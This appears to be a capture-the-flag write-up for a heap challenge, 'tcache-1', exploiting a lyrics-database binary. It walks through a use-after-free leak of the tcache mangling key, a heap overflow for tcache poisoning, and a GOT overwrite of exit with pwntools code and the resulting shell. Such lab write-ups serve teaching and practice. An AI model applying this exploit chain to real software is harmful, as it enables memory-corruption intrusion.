# tcache-1

```
Lyrics Database Engine v13.37
--------------------------------------------------------------------------------
--------------------------------------------------------------------------------
What would you like to do?
1. Save a song
2. Edit lyrics
3. Delete song
4. Exit
--------------------------------------------------------------------------------
Choice >>>
```

Given the modern libc version as well as no PIE and partial RELRO, we can reasonably assume this is some kind of GOT overwrite problem.

Allocate two chunks via option 1, filling them with garbage data.

```py
for i in range(2):
    p.sendline(b'1')
    p.sendline(b'%i' % i)
    p.sendline(cyclic(15))
```

Free both chunks using option 3, placing them in the tcache bins.

```py
for i in range(2):
    p.sendline(b'3')
    p.sendline(b'%i' % i)
```



Take a look at the `edit()` function:

```c
void edit() {
    printf("Which memory slot would you like to edit >>> ");

    int slot;
    scanf("%d", &slot);

    if (slot > 9 || slot < 0) {
        printf("<<< Invalid index\n");
    }
    else {
        char* song = chunks[slot];
        printf("<<< Updating lyrics for song: %s", song);
        printf("Enter up to 128 characters of lyrics >>> ");

        read(stdin, song + 0x10, 0x90);
    }
}
```

There are two vulnerabilities here.  `edit()` prints the contents of a song without checking if it exists.  This is a view-after-free bug, and gives us a leak since freed chunks are placed in the tcache.  Additionally, we are allowed to write 0x90 bytes into this chunk.  Given the fact that `create()` only allocated 0x80 bytes, we have a substantial heap overflow here in the `edit()` function.

 Leak the XOR key used for pointer mangling in the tcache.

 ```py
p.sendline(b'2')
p.sendline(b'0')
p.recvuntil(b'song: ')
key = int.from_bytes(p.recvline().strip(), 'little')
log.info(f"Leaked tcache pointer key: {hex(key)}")
```

Overwrite the next chunk's `bk` pointer with the address of a GOT entry to overwrite.  Most convenient here is `exit`.

```py
p.send(cyclic(120) + p64(0x91) + p64(e.got['exit'] ^ key))
```

Allocate index 1 to set up our GOT pointer.

```py
p.sendline(b'1')
p.sendline(b'0')
p.sendline(cyclic(15))
```

Finally, the next address to be returned from the tcache will be in the GOT.  Allocate once more and overwrite the GOT with our win condition.

```py
p.sendline(b'1')
p.sendline(b'1')
p.send(p64(e.sym['admin_console']))
```

`exit` now points to `admin_console`.  Use option 4 to get shell.

```py
p.sendline(b'4')
```

```
<<< Welcome to admin console
$ cat flag.txt
flag{U_cant_always_G3T_Wh4t_UWant}
```
